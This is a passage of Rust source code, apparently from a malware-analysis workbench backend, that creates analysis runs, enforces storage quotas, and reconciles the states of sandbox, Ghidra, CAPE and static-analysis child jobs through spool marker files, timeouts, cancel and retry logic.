    let mut run_id = workbench_domain::run_id_for(&idempotency, windows[0], "");
    for window in windows {
        let candidate = workbench_domain::run_id_for(&idempotency, window, "");
        if let Some(existing) = crate::workbench_es::find_run(&state.es, &candidate, &request.owner).await {
            if !workbench_domain::is_terminal_state(&existing.state) {
                return Ok((existing, true));
            }
            if candidate == run_id {
                // This window's id is taken by a run that already finished.
                let salt = chrono::Utc::now().timestamp_nanos_opt().unwrap_or_default().to_string();
                run_id = workbench_domain::run_id_for(&idempotency, windows[0], &salt);
            }
        }
    }
    let count = crate::workbench_es::count_runs(&state.es)
        .await
        .map_err(CreateRunError::Storage)?;
    if count >= workbench_domain::MAX_RUNS {
        return Err(CreateRunError::Validation(
            "analysis run retention limit reached; runs leave the store when their auto-delete date passes".into(),
        ));
    }
    let owned = crate::workbench_es::count_runs_for_owner(&state.es, &request.owner)
        .await
        .map_err(CreateRunError::Storage)?;
    if owned >= workbench_domain::MAX_RUNS_PER_OWNER {
        return Err(CreateRunError::Validation(
            "this account has reached its analysis run limit; archive old runs before creating more".into(),
        ));
    }

    // Archived runs stay in the store, so they count toward the account's
    // share of it: one account cannot take the whole store.
    let retained = crate::workbench_es::count_retained_runs_for_owner(&state.es, &request.owner)
        .await
        .map_err(CreateRunError::Storage)?;
    if retained >= workbench_domain::MAX_RETAINED_PER_OWNER {
        return Err(CreateRunError::Validation(format!(
            "this account holds {retained} stored runs, archived ones included, and may hold at most {}; \
             runs leave the store when their auto-delete date passes",
            workbench_domain::MAX_RETAINED_PER_OWNER
        )));
    }

    let now = chrono::Utc::now().to_rfc3339();
    let registry = workbench_domain::registry(&classification);
    // #4031: a route that is not applicable or not ready cannot be queued. The
    // catalog shows the reason, so the refusal names the same reason.
    for selection in &selections {
        if let Some(analyzer) = workbench_domain::analyzer_by_id(&registry, &selection.analyzer_id) {
            if !analyzer.applicable || !analyzer.available {
                return Err(CreateRunError::Validation(format!(
                    "{} cannot be queued for this payload: {}",
                    analyzer.display_name, analyzer.reason
                )));
            }
        }
    }
    // Fetched once, up front, only when a "deterministic" child is
    // actually selected — see fetch_yara_matches's own doc comment for why
    // this has to happen here rather than inside submit_child.
    let yara_matches = if selections.iter().any(|s| s.analyzer_id == "deterministic") {
        fetch_yara_matches(&state.es, &hash).await
    } else {
        Vec::new()
    };
    let run_expires_at = crate::run_options::expires_at(chrono::Utc::now(), privacy.auto_delete_days);
    let mut marker_run = crate::run_options::MarkerRun::new(&run_id, &run_expires_at, chrono::Utc::now());
    marker_run.url = url_target.clone();
    marker_run.tools = tools.clone();
    marker_run.owner = request.owner.clone();
    let mut children = Vec::with_capacity(selections.len());
    for selection in &selections {
        let analyzer = workbench_domain::analyzer_by_id(&registry, &selection.analyzer_id);
        let (display_name, detonates, gpu, local_only) = analyzer
            .map(|a| (a.display_name.clone(), a.detonates, a.gpu, a.local_only))
            .unwrap_or_default();
        let deadline =
            chrono::Utc::now() + chrono::Duration::seconds(selection.options.timeout_seconds);
        let queue_deadline =
            chrono::Utc::now() + chrono::Duration::seconds(selection.options.max_queue_age_seconds);
        let mut child = WorkbenchChild {
            analyzer_id: selection.analyzer_id.clone(),
            display_name,
            state: "queued".into(),
            options: selection.options.clone(),
            created_at: now.clone(),
            updated_at: now.clone(),
            deadline: deadline.to_rfc3339(),
            queue_deadline: queue_deadline.to_rfc3339(),
            attempts: 1,
            detonates,
            gpu,
            local_only,
            run_options: crate::run_options::route_spec(&selection.analyzer_id)
                .map(|_| selection.run.clone()),
            ..Default::default()
        };
        match analyzer {
            Some(a) if !a.applicable || !a.available => {
                child.state = "skipped".into();
                child.reason = a.reason.clone();
            }
            _ => {
                if let Err(error) = submit_child(&hash, &classification, &mut child, &yara_matches, &marker_run) {
                    child.state = "failed".into();
                    child.reason = error;
                    child.retryable = child.attempts <= child.options.retry_limit;
                }
            }
        }
        children.push(child);
    }

    let mut run = WorkbenchRun {
        schema_version: workbench_domain::SCHEMA_VERSION,
        id: run_id,
        payload_sha256: hash,
        payload_kind: classification.code,
        owner: request.owner,
        recipe_id,
        recipe_revision,
        recipe_name,
        recipe_snapshot: selections,
        visibility: privacy.visibility.clone(),
        expires_at: run_expires_at,
        shares: Vec::new(),
        url: url_target,
        tools,
        purge: Value::Null,
        idempotency_key: idempotency,
        state: "queued".into(),
        created_at: now.clone(),
        updated_at: now,
        children,
        archived: false,
        archived_at: String::new(),
        archived_by: String::new(),
    };
    workbench_domain::update_run_state(&mut run);
    crate::workbench_es::create_or_reuse_run(&state.es, run)
        .await
        .map_err(CreateRunError::Storage)
}

/// reconcileWorkbenchRun: re-checks each non-terminal child against local
/// results/status, applies queue/run timeouts. Returns (run, changed).
pub fn reconcile_run(run: WorkbenchRun) -> (WorkbenchRun, bool) {
    if run
        .children
        .iter()
        .all(|c| workbench_domain::is_terminal_state(&c.state))
    {
        return (run, false);
    }
    reconcile_observations(run, &local_sandbox_results(), &sandbox_status())
}

fn reconcile_observations(mut run: WorkbenchRun, sandbox_results: &[Value], status: &Value) -> (WorkbenchRun, bool) {
    let now = chrono::Utc::now();
    let now_str = now.to_rfc3339();

    for child in run.children.iter_mut() {
        if workbench_domain::is_terminal_state(&child.state) {
            continue;
        }
        child.stale = false;
        match child.analyzer_id.as_str() {
            "ghidra" => {
                let target = if child.target_hash.is_empty() {
                    run.payload_sha256.clone()
                } else {
                    child.target_hash.clone()
                };
                let read = read_named_result(Root::GhidraResults, "_ghidra.json", &target);
                if fail_on_oversized(child, &read, &now_str) {
                    continue;
                }
                if let Some(result) = read
                    .found()
                    .filter(|r| result_after(r["completed_at"].as_str().unwrap_or(""), &child.created_at))
                {
                    child.updated_at = now_str.clone();
                    child.cancelable = false;
                    child.result_url = format!("/ghidra/{target}");
                    if result["exit_status"].as_str() == Some("error") {
                        child.state = "failed".into();
                        child.reason = result["error"]
                            .as_str()
                            .filter(|s| !s.is_empty())
                            .unwrap_or("Ghidra analysis failed")
                            .to_string();
                        child.retryable = child.attempts <= child.options.retry_limit;
                    } else {
                        child.state = "completed".into();
                        child.reason.clear();
                        let functions = count(&result["functions"]);
                        let imports = count(&result["imports"]);
                        let findcrypt = count(&result["findcrypt"]);
                        child.summary = format!(
                            "{functions} functions; {imports} imports; {findcrypt} crypto hit(s)"
                        );
                    }
                    continue;
                }
                if let Some((state, reason)) = marker_state(Root::GhidraRequests, &target) {
                    child.state = state.clone();
                    child.reason = reason;
                    child.cancelable = state == "queued";
                    if state == "failed" {
                        child.retryable = child.attempts <= child.options.retry_limit;
                    }
                }
                child.stale =
                    workbench_domain::spool_status_stale(Root::GhidraResults, Root::GhidraRequests);
            }
            "revdeck" => {
                let target = if child.target_hash.is_empty() {
                    run.payload_sha256.clone()
                } else {
                    child.target_hash.clone()
                };
                let read = read_named_result(Root::RevdeckResults, "_revdeck.json", &target);
                if fail_on_oversized(child, &read, &now_str) {
                    continue;
                }
                if let Some(result) = read
                    .found()
                    .filter(|r| result_after(r["completed_at"].as_str().unwrap_or(""), &child.created_at))
                {
                    child.updated_at = now_str.clone();
                    child.cancelable = false;
                    child.result_url = format!("/revdeck/{target}");
                    let revdeck = &result["revdeck"];
                    if result["exit_status"].as_str() == Some("error") || revdeck.is_null() {
                        child.state = "failed".into();
                        child.reason = result["error"]
                            .as_str()
                            .filter(|s| !s.is_empty())
                            .unwrap_or("Rev\u{b7}Deck produced no usable answer")
                            .to_string();
                        child.retryable = child.attempts <= child.options.retry_limit;
                    } else {
                        child.state = "completed".into();
                        child.reason.clear();
                        child.summary = format!(
                            "{} ({}): {} tool call(s)",
                            revdeck["workflow"].as_str().unwrap_or(""),
                            revdeck["status"].as_str().unwrap_or(""),
                            revdeck["tool_calls"].as_i64().unwrap_or(0)
                        );
                    }
                    continue;
                }
                if let Some((state, reason)) = marker_state(Root::RevdeckRequests, &target) {
                    child.state = state.clone();
                    child.reason = reason;
                    child.cancelable = state == "queued";
                    if state == "failed" {
                        child.retryable = child.attempts <= child.options.retry_limit;
                    }
                }
            }
            "cape" => {
                let target = if child.target_hash.is_empty() {
                    run.payload_sha256.clone()
                } else {
                    child.target_hash.clone()
                };
                let read = read_named_result(Root::CapeResults, "_cape.json", &target);
                if fail_on_oversized(child, &read, &now_str) {
                    continue;
                }
                if let Some(result) = read
                    .found()
                    .filter(|r| result_after(r["completed_at"].as_str().unwrap_or(""), &child.created_at))
                {
                    let (state, reason, summary) = cape_outcome(&result);
                    child.updated_at = now_str.clone();
                    child.cancelable = false;
                    child.result_url = format!("/cape/{target}");
                    child.retryable = state == "failed" && child.attempts <= child.options.retry_limit;
                    child.state = state;
                    child.reason = reason;
                    child.summary = summary;
                    continue;
                }
                if let Some((state, reason)) = marker_state(Root::CapeRequests, &target) {
                    child.state = state.clone();
                    child.reason = reason;
                    child.cancelable = state == "queued";
                    if state == "failed" {
                        child.retryable = child.attempts <= child.options.retry_limit;
                    }
                }
            }
            "statictools" => {
                let target = if child.target_hash.is_empty() { run.payload_sha256.clone() } else { child.target_hash.clone() };
                let read = read_named_result(Root::GhidraResults, "_statictools.json", &target);
                if fail_on_oversized(child, &read, &now_str) {
                    continue;
                }
                if let Some(result) = read
                    .found()
                    .filter(|r| result_after(r["completed_at"].as_str().unwrap_or(""), &child.created_at))
                {
                    child.updated_at = now_str.clone();
                    child.cancelable = false;
                    child.result_url = format!("/payloads/{target}");
                    if result["exit_status"].as_str() == Some("error") {
                        child.state = "failed".into();
                        child.reason = result["error"].as_str().filter(|s| !s.is_empty()).unwrap_or("statictools failed").to_string();
                        child.retryable = child.attempts <= child.options.retry_limit;
                    } else {
                        child.state = "completed".into();
                        child.reason.clear();
                        child.summary = statictools_summary(&result);
                    }
                    continue;
                }
                if let Some((state, reason)) = marker_state_with(Root::GhidraRequests, &target, STATICTOOLS_SUFFIX) {
                    child.state = state.clone();
                    child.reason = reason;
                    child.cancelable = state == "queued";
                    if state == "failed" {
                        child.retryable = child.attempts <= child.options.retry_limit;
                    }
                }
                child.stale = workbench_domain::spool_status_stale(Root::GhidraResults, Root::GhidraRequests);
            }
            "linux-sandbox" | "windows-sandbox" | "windows-ghosts" | "browser-check" => {
                let wanted_prefix = match child.analyzer_id.as_str() {
                    "windows-sandbox" | "browser-check" => "windows-",
                    "windows-ghosts" => "windows-ghosts-",
                    _ => "linux-",
                };
                let found = sandbox_results.iter().find(|r| {
                    let job = r["job"].as_str().unwrap_or("");
                    if (child.analyzer_id == "windows-sandbox" || child.analyzer_id == "browser-check") && job.starts_with("windows-ghosts-")
                    {
                        return false;
                    }
                    // #4221: the Browser-only check and a Windows sandbox URL run
                    // share the spool; the result says which route made it.
                    let browser_result = r["route"].as_str() == Some("browser-check");
                    if (child.analyzer_id == "browser-check") != browser_result {
                        return false;
                    }
                    // A result belongs to the run it names, and only to it (#4582).
                    if !belongs_to_run(r, &run.id, &child.analyzer_id) {
                        return false;
                    }
                    r["sha256"].as_str() == Some(run.payload_sha256.as_str())
                        && job.starts_with(wanted_prefix)
                        && (result_after(
                            r["requested_at"].as_str().unwrap_or(""),
                            &child.created_at,
                        ) || result_after(
                            r["completed_at"].as_str().unwrap_or(""),
                            &child.created_at,
                        ))
                });
                if let Some(result) = found {
                    child.updated_at = now_str.clone();
                    child.cancelable = false;
                    // #4041: the dashboard shows a run on the payload's Sandbox
                    // tab; its /sandbox/{x} route expects a payload hash, so a
                    // job id there opened "no captured payload".
                    child.result_url = format!("/payloads/{}/sandbox", run.payload_sha256);
                    child.job = result["job"].as_str().unwrap_or("").to_string();
                    let incomplete = result["incomplete"].as_bool().unwrap_or(false);
                    if incomplete || result["run_status"].as_str() == Some("failed") {
                        child.state = "failed".into();
                        child.reason = result["failure_reason"]
                            .as_str()
                            .filter(|s| !s.is_empty())
                            .or_else(|| result["timeout_reason"].as_str().filter(|s| !s.is_empty()))
                            .unwrap_or("sandbox analysis failed")
                            .to_string();
                        child.retryable = child.attempts <= child.options.retry_limit;
                    } else {
                        child.state = "completed".into();
                        child.reason.clear();
                        let techniques = count(&result["techniques"]);
                        let assessment = match crate::run_viewer::sandbox_assessment(result) {
                            Some((score, _)) => format!("risk {score}/100 ({})", result["risk_level"].as_str().unwrap_or("")),
                            None => "assessment unavailable".into(),
                        };
                        child.summary = format!("{assessment}; {techniques} ATT&CK technique(s)");
                    }
                    continue;
                }
                if let Some(job) = status["jobs"].as_array().into_iter().flatten().find(|job| {
                    belongs_to_run(job, &run.id, &child.analyzer_id)
                        && job["sha256"].as_str() == Some(run.payload_sha256.as_str())
                        && result_after(
                            job["requested_at"].as_str().unwrap_or(""),
                            &child.created_at,
                        )
                }) {
                    let raw = job["state"].as_str().unwrap_or("").trim();
                    child.state = normalize_queue_state(raw);
                    child.reason = if child.state == "unknown" {
                        // Keep the worker's diagnostic bounded and single-line.
                        let word: String = raw.chars().take(48)
                            .map(|c| if c.is_ascii_graphic() { c } else { '?' })
                            .collect();
                        format!("unknown sandbox worker state: {}", if word.is_empty() { "empty" } else { &word })
                    } else {
                        "reported by the sandbox worker".into()
                    };
                    child.cancelable = false;
                }
                // #4787: a request the host could not run (its guest never
                // started, or the runner died before writing a result) is
                // renamed `.request.failed`. Fail the child at once instead of
                // keeping it waiting until its deadline.
                if matches!(child.analyzer_id.as_str(), "windows-sandbox" | "browser-check")
                    && matches!(child.state.as_str(), "queued" | "claimed" | "running")
                {
                    let name = format!("{}.request.failed", run.payload_sha256);
                    let failed = host().stat(Root::WindowsSandboxRequests, &name).ok().and_then(|entry| {
                        let value = host().read_json(Root::WindowsSandboxRequests, &name, MAX_MARKER_READ_BYTES)?;
                        windows_host_failure(&value, entry.modified_ms, &run.id, &child.analyzer_id, &child.created_at)
                    });
                    if let Some(reason) = failed {
                        child.state = "failed".into();
                        child.reason = reason.into();
                        child.retryable = child.attempts <= child.options.retry_limit;
                        child.cancelable = false;
                        child.updated_at = now_str.clone();
                        continue;
                    }
                }
                if child.state == "queued"
                    && !marker_root(&child.analyzer_id).is_some_and(|root| {
                        host().configured(root) && marker_exists(root, &run.payload_sha256, ".request")
                    })
                {
                    if matches!(child.analyzer_id.as_str(), "windows-sandbox" | "browser-check") {
                        if let Some(reason) = host()
                            .read_json(Root::WindowsSandboxRequests, &format!("{}.request.rejected", run.payload_sha256), 4096)
                            .and_then(|v| windows_rejection(&v, &run.id, &child.analyzer_id))
                        {
                            child.state = "failed".into();
                            child.reason = reason.into();
                            child.retryable = child.attempts <= child.options.retry_limit;
                            child.cancelable = false;
                            continue;
                        }
                    }
                    child.state = "claimed".into();
                    child.reason = "accepted by the host-side handoff".into();
                    child.cancelable = false;
                }
                let worker_state = status["worker_state"].as_str().unwrap_or("");
                child.stale =
                    worker_state == "stale" || status["handoff_stale"].as_bool().unwrap_or(false);
            }
            _ => {}
        }
        if is_serial_sandbox_route(&child.analyzer_id) {
            let load = if matches!(child.state.as_str(), "queued" | "claimed") {
                route_load(child, &run.payload_sha256, &run.id, status)
            } else {
                RouteLoad::default()
            };
            pace_serial_child(child, load, now);
        }
        if child.state == "queued" && now_str.as_str() > child.queue_deadline.as_str() {
            child.state = "timed_out".into();
            child.reason = "maximum queue age exceeded".into();
            child.cancelable = false;
            child.retryable = child.attempts <= child.options.retry_limit;
            // #4621: the host must not detonate a request the run has given up
            // on. On these routes the marker carries this run's options and a
            // second run of the target is refused while it waits, so it is this
            // child's own; a worker that claimed it meanwhile has renamed it.
            if is_serial_sandbox_route(&child.analyzer_id) {
                if let Some(root) = marker_root(&child.analyzer_id).filter(|root| host().configured(*root)) {
                    let _ = host().remove(root, &format!("{}.request", run.payload_sha256));
                }
            }
        } else if child.state == "unknown" {
            // #4070: the worker may still own this request. Leave its deadline
            // visible to source health, even if the next status read is empty.
            child.retryable = false;
            child.cancelable = false;
        } else if !workbench_domain::is_terminal_state(&child.state)
            && now_str.as_str() > child.deadline.as_str()
        {
            child.state = "timed_out".into();
            child.reason = "analysis timeout exceeded".into();
            child.cancelable = false;
            child.retryable = child.attempts <= child.options.retry_limit;
        }
        child.updated_at = now_str.clone();
    }
    let _ = now;
    workbench_domain::update_run_state(&mut run);
    (run, true)
}

/// The longest a serial-route child waits for its host before the ordinary
/// queue and analysis timeouts apply again (#4621): about 45 Windows runs.
const HOST_QUEUE_WAIT_CAP: chrono::Duration = chrono::Duration::hours(6);

/// The routes whose host detonates one request at a time (#4621).
fn is_serial_sandbox_route(analyzer_id: &str) -> bool {
    matches!(analyzer_id, "linux-sandbox" | "windows-sandbox" | "windows-ghosts" | "browser-check")
}

/// What a serial route's host is doing besides this child (#4621): other runs
/// it is running now, and other runs waiting. `egress` (#4641): for a
/// real-network child, the runs the other sandbox route is running, since both
/// routes share one egress gateway and its host holds this child back while
/// the other route has it.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
struct RouteLoad {
    running: usize,
    waiting: usize,
    egress: usize,
}

/// The network modes that go out through the shared egress gateway (netgw.py
/// REAL_NET_MODES): one such run at a time across the Linux and Windows routes.
fn uses_egress_gateway(child: &WorkbenchChild) -> bool {
    child
        .run_options
        .as_ref()
        .is_some_and(|options| matches!(options.network_mode.as_str(), "tor" | "guarded" | "proxy"))
}

/// The sandbox route whose gateway competes with this one for the egress gateway.
fn egress_peer_route(analyzer_id: &str) -> Option<&'static str> {
    match analyzer_id {
        "linux-sandbox" => Some("windows-sandbox"),
        "windows-sandbox" | "browser-check" => Some("linux-sandbox"),
        _ => None,
    }
}

/// How many runs a route's host is running now: its spool's claimed requests
/// and, for the Linux route, the worker's running jobs.
fn running_on_route(analyzer_id: &str, status: &Value) -> usize {
    let mut running = 0;
    if let Some(root) = marker_root(analyzer_id).filter(|root| host().configured(*root)) {
        if let Ok(entries) = host().list(root, &ListFilter { files_only: true, ..Default::default() }) {
            running += entries.iter().filter(|entry| entry.name.ends_with(".request.running")).count();
        }
    }
    if analyzer_id == "linux-sandbox" {
        running += status["jobs"]
            .as_array()
            .into_iter()
            .flatten()
            .filter(|job| job["state"].as_str() == Some("running"))
            .count();
    }
    running
}

/// The other runs' requests in a route's spool (#4621): `.request` waits for
/// the worker, `.request.running` is the one it is detonating. `names` are the
/// spool's file names.
fn spool_load<'a>(names: impl IntoIterator<Item = &'a str>, hash: &str) -> RouteLoad {
    let own = format!("{hash}.");
    let mut load = RouteLoad::default();
    for name in names.into_iter().filter(|name| !name.starts_with(&own)) {
        if name.ends_with(".request.running") {
            load.running += 1;
        } else if name.ends_with(".request") {
            load.waiting += 1;
        }
    }
    load
}

/// The child's route load: its spool and, for the Linux route, whose handoff
/// moves a request into the worker's own queue at once, that queue's jobs.
fn route_load(child: &WorkbenchChild, hash: &str, run_id: &str, status: &Value) -> RouteLoad {
    let analyzer_id = child.analyzer_id.as_str();
    let mut load = RouteLoad::default();
    if let Some(root) = marker_root(analyzer_id).filter(|root| host().configured(*root)) {
        if let Ok(entries) = host().list(root, &ListFilter { files_only: true, ..Default::default() }) {
            load = spool_load(entries.iter().map(|entry| entry.name.as_str()), hash);
        }
    }
    if analyzer_id == "linux-sandbox" {
        for job in status["jobs"].as_array().into_iter().flatten() {
            if job["sha256"].as_str() == Some(hash) && belongs_to_run(job, run_id, analyzer_id) {
                continue;
            }
            match job["state"].as_str().unwrap_or("") {
                "running" => load.running += 1,
                "queued" => load.waiting += 1,
                _ => {}
            }
        }
    }
    if uses_egress_gateway(child) {
        if let Some(peer) = egress_peer_route(analyzer_id) {
            load.egress = running_on_route(peer, status);
        }
    }
    load
}

/// #4621: a serial route's host detonates one run at a time, 5-8 minutes each
/// on the Windows sandbox. While it is busy with another run, a child that is
/// still waiting (queued, or handed off into the worker's queue) is in that
/// queue, not lost: its queue age and its analysis time do not run, so both
/// deadlines move with the queue and the reason says so. The first time the
/// host is seen working on the child itself, its analysis time starts there.
/// A marker the host left behind (a worker that died mid-run) must not hold a
/// child forever: past HOST_QUEUE_WAIT_CAP from its creation the deadlines no
/// longer move and the ordinary timeouts apply.
fn pace_serial_child(child: &mut WorkbenchChild, load: RouteLoad, now: chrono::DateTime<chrono::Utc>) {
    let timeout = chrono::Duration::seconds(child.options.timeout_seconds);
    let waiting = matches!(child.state.as_str(), "queued" | "claimed");
    let within_cap = chrono::DateTime::parse_from_rfc3339(&child.created_at)
        .map_or(true, |created| now < created + HOST_QUEUE_WAIT_CAP);
    if waiting && (load.running > 0 || load.egress > 0) && within_cap {
        child.queue_deadline = (now + chrono::Duration::seconds(child.options.max_queue_age_seconds)).to_rfc3339();
        child.deadline = (now + timeout).to_rfc3339();
        child.reason = match (load.running, load.waiting) {
            (0, _) => "waiting for the egress gateway: the other sandbox route is running a run (one real-network run at a time)"
                .to_string(),
            (_, 0) => "waiting for the host-side worker: it is running another run of this route".to_string(),
            (_, n) => format!(
                "waiting for the host-side worker: it is running another run of this route, {n} more waiting"
            ),
        };
        return;
    }
    if matches!(child.state.as_str(), "claimed" | "running") && child.started_at.is_empty() {
        child.started_at = now.to_rfc3339();
        let from_start = now + timeout;
        let earlier = chrono::DateTime::parse_from_rfc3339(&child.deadline).map_or(true, |deadline| deadline < from_start);
        if earlier {
            child.deadline = from_start.to_rfc3339();
        }
    }
}

fn normalize_queue_state(state: &str) -> String {
    match state.trim().to_ascii_lowercase().as_str() {
        "queued" | "pending" => "queued",
        "claimed" => "claimed",
        "running" => "running",
        "failed" | "error" => "failed",
        _ => "unknown",
    }
    .to_string()
}

/// What a finished `{sha256}_cape.json` means for its workbench child:
/// (state, reason, summary). The CAPE worker writes `exit_status: "error"`
/// with an `error` text when the analysis could not run; otherwise `score`,
/// `signatures` and `category` are CAPE's own.
fn cape_outcome(result: &Value) -> (String, String, String) {
    if result["exit_status"].as_str() == Some("error") {
        let reason = result["error"]
            .as_str()
            .filter(|s| !s.is_empty())
            .unwrap_or("CAPE analysis failed")
            .to_string();
        return ("failed".into(), reason, String::new());
    }
    let signatures = count(&result["signatures"]);
    let score = result["score"]
        .as_f64()
        .map(|s| format!("{s:.1}"))
        .unwrap_or_else(|| "unscored".into());
    let category = result["category"].as_str().unwrap_or("file");
    (
        "completed".into(),
        String::new(),
        format!("malscore {score}; {signatures} signature(s); {category}"),
    )
}

// A terminal marker names the exact run and route. Never display arbitrary
// spool text or apply an earlier same-hash rejection to another run.
fn windows_rejection(value: &Value, run: &str, route: &str) -> Option<&'static str> {
    if value["run_id"] != run || value["route"] != route {
        return None;
    }
    Some(match value["code"].as_str()? {
        "missing-sample" => "no cached sample or capture named by this SHA-256",
        "store-unavailable" => "sample store unavailable, retry when storage recovers",
        "lookup-timeout" => "sample lookup exceeded its time budget",
        "invalid" => "host rejected the request or the sample did not match its SHA-256",
        _ => return None,
    })
}

/// The most of a request marker the reconcile reads (its options and tools).
const MAX_MARKER_READ_BYTES: u64 = 64 * 1024;

/// #4787: whether a `.request.failed` marker is this attempt's: it names this
/// run and route, and it is not older than the attempt (a retry of the same
/// run writes a new marker after the earlier attempt's failed one).
fn windows_host_failure(
    value: &Value,
    modified_ms: Option<i64>,
    run: &str,
    route: &str,
    created_at: &str,
) -> Option<&'static str> {
    if value["run_id"] != run || value["route"] != route {
        return None;
    }
    let modified = chrono::DateTime::from_timestamp_millis(modified_ms?)?;
    let created = chrono::DateTime::parse_from_rfc3339(created_at).ok()?;
    if modified < created - chrono::Duration::seconds(2) {
        return None;
    }
    Some("the Windows sandbox host could not run this request and wrote no result; see the host worker journal")
}

const MARKER_STATES: &[(&str, &str, &str)] = &[
    (
        ".request.running",
        "running",
        "claimed by the host-side worker",
    ),
    (".request", "queued", "waiting for the host-side worker"),
    (
        ".request.failed",
        "failed",
        "host-side worker marked the request failed",
    ),
    (
        ".request.invalid",
        "failed",
        "host-side worker rejected the request",
    ),
    (
        ".request.missing-sample",
        "failed",
        "host-side worker could not resolve the captured sample",
    ),
];

fn marker_exists(root: Root, hash: &str, suffix: &str) -> bool {
    if !crate::payload_paths::is_valid_hash(hash) {
        return false;
    }
    host().stat(root, &format!("{hash}{suffix}")).map(|entry| !entry.is_dir).unwrap_or(false)
}

/// One `list` per call: a remote spool would otherwise cost one round trip
/// per possible marker suffix.
fn marker_state(root: Root, hash: &str) -> Option<(String, String)> {
    marker_state_with(root, hash, ".request")
}

/// `marker_state` for a marker family other than `.request` (#4225: the
/// statictools requests share the Ghidra spool under `.statictools`).
fn marker_state_with(root: Root, hash: &str, base: &str) -> Option<(String, String)> {
    if !crate::payload_paths::is_valid_hash(hash) {
        return None;
    }
    let names: std::collections::HashSet<String> = host()
        .list(root, &ListFilter { prefix: hash.into(), files_only: true, ..Default::default() })
        .ok()?
        .into_iter()
        .map(|entry| entry.name)
        .collect();
    MARKER_STATES
        .iter()
        .find(|(suffix, _, _)| names.contains(&format!("{hash}{}", suffix.replacen(".request", base, 1))))
        .map(|(_, state, reason)| (state.to_string(), reason.to_string()))
}

pub async fn get_run(
    state: &AppState,
    id: &str,
    owner: &str,
) -> Result<WorkbenchRun, crate::workbench_es::UpdateRunError> {
    crate::workbench_es::update_run(&state.es, id, owner, |run| {
        let (reconciled, changed) = reconcile_run(std::mem::take(run));
        *run = reconciled;
        Ok(changed)
    })
    .await
}

pub async fn child_action(
    state: &AppState,
    run_id: &str,
    analyzer_id: &str,
    action: &str,
    owner: &str,
) -> Result<WorkbenchRun, crate::workbench_es::UpdateRunError> {
    // #3984: a cancel removes the shared host-side request, so it is refused
    // while another run still depends on that request.
    if action == "cancel" {
        if let Some(run) = crate::workbench_es::find_run(&state.es, run_id, owner).await {
            if let Some(child) = run.children.iter().find(|c| c.analyzer_id == analyzer_id) {
                let hash = if child.target_hash.is_empty() {
                    run.payload_sha256.clone()
                } else {
                    child.target_hash.clone()
                };
                match crate::workbench_es::request_shared_with_other_run(&state.es, run_id, &hash, analyzer_id).await {
                    Ok(false) => {}
                    Ok(true) => {
                        return Err(crate::workbench_es::UpdateRunError::Mutate(
                            "this request is shared with another run and cannot be cancelled here".to_string(),
                        ))
                    }
                    Err(error) => return Err(crate::workbench_es::UpdateRunError::Storage(error)),
                }
            }
        }
    }
    crate::workbench_es::update_run(&state.es, run_id, owner, |run| {
        let (reconciled, _) = reconcile_run(std::mem::take(run));
        *run = reconciled;
        let Some(index) = run
            .children
            .iter()
            .position(|c| c.analyzer_id == analyzer_id)
        else {
            return Err("analyzer not found on this run".to_string());
        };
        match action {
            "cancel" => {
                let cancelable = run.children[index].cancelable;
                let queued = run.children[index].state == "queued";
                // A child that has outlived its own queue deadline is stuck by
                // definition, and refusing to cancel it leaves the operator no
                // way out at all. Observed live: a revdeck child sat "queued"
                // for 24 hours against a 30-minute max_queue_age, with
                // updated_at never advancing, because nothing reconciles a run
                // except an explicit fetch of that run -- there is no sweeper.
                // Cancel then compounded it: child_action reconciles first, so
                // the same call moved the child to timed_out and *then*
                // rejected it for no longer being queued.
                let now = chrono::Utc::now().to_rfc3339();
                let child_state = run.children[index].state.clone();
                let expired = child_state != "unknown" && !workbench_domain::is_terminal_state(&child_state)
                    && (now.as_str() > run.children[index].queue_deadline.as_str()
                        || now.as_str() > run.children[index].deadline.as_str());
                if !expired && (!cancelable || !queued) {
                    return Err(format!(
                        "cannot cancel a child in state \"{child_state}\""
                    ));
                }
                let target_hash = if run.children[index].target_hash.is_empty() {
                    run.payload_sha256.clone()
                } else {
                    run.children[index].target_hash.clone()
                };
                let Some(root) = marker_root(analyzer_id).filter(|root| host().configured(*root)) else {
                    return Err("analyzer does not support cancellation".to_string());
                };
                match host().remove(root, &format!("{target_hash}.request")) {
                    Ok(()) => {}
                    // No marker left. Normally that means a worker claimed the
                    // request and cancelling would race it -- but once the
                    // child has outlived its deadline, "claimed" has stopped
                    // being a useful story: whatever took it is not coming
                    // back, and the operator still needs the run to end.
                    Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                        if !expired {
                            return Err(
                                "request was already claimed and cannot be cancelled".to_string()
                            );
                        }
                    }
                    Err(error) => return Err(error.to_string()),
                }
                let child = &mut run.children[index];
                child.state = "cancelled".into();
                child.reason = "queued request cancelled".into();
                child.cancelable = false;
                child.retryable = child.attempts <= child.options.retry_limit;
            }
            "retry" => {
                let retryable = run.children[index].retryable;
                let attempts_ok =
                    run.children[index].attempts <= run.children[index].options.retry_limit;
                if !retryable || !attempts_ok {
                    return Err("retry limit reached or child is not retryable".to_string());
                }
                // #4221: a URL run has no sample to classify.
                let classification = if run.url.is_some() {
                    workbench_domain::url_classification()
                } else {
                    let payload = resolve_payload(&run.payload_sha256)
                        .map_err(|_| "captured payload not found".to_string())?;
                    crate::payload_paths::classify_captured(&payload).map_err(|e| e.to_string())?.0
                };
                let now = chrono::Utc::now();
                {
                    let child = &mut run.children[index];
                    child.attempts += 1;
                    child.created_at = now.to_rfc3339();
                    child.deadline = (now
                        + chrono::Duration::seconds(child.options.timeout_seconds))
                    .to_rfc3339();
                    child.queue_deadline = (now
                        + chrono::Duration::seconds(child.options.max_queue_age_seconds))
                    .to_rfc3339();
                    child.reason.clear();
                    child.summary.clear();
                    child.result_url.clear();
                    child.stale = false;
                    child.retryable = false;
                    child.cancelable = false;
                }
                let hash = run.payload_sha256.clone();
                let marker_run = retry_marker_run(run);
                let child = &mut run.children[index];
                // No YARA fetch on retry — see this file's module doc
                // comment and fetch_yara_matches' own comment for why.
                if let Err(error) = submit_child(&hash, &classification, child, &[], &marker_run) {
                    child.state = "failed".into();
                    child.reason = error;
                    child.retryable = child.attempts <= child.options.retry_limit;
                }
            }
            _ => return Err("unknown child action".to_string()),
        }
        workbench_domain::update_run_state(run);
        Ok(true)
    })
    .await
}

/// The stored run as its retried child's request sees it.
fn retry_marker_run(run: &WorkbenchRun) -> crate::run_options::MarkerRun {
    let mut marker_run = crate::run_options::MarkerRun::new(&run.id, &run.expires_at, chrono::Utc::now());
    marker_run.url = run.url.clone();
    marker_run.tools = run.tools.clone();
